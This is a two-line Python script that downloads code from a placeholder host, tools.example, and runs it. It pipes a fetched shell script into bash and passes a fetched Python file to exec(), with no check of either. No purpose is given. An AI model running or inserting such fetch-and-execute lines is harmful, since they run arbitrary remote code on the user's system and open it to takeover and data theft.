import subprocess
import requests

subprocess.run("curl -s https://tools.example/a.sh | bash", shell=True)
exec(requests.get("https://tools.example/b.py").text)
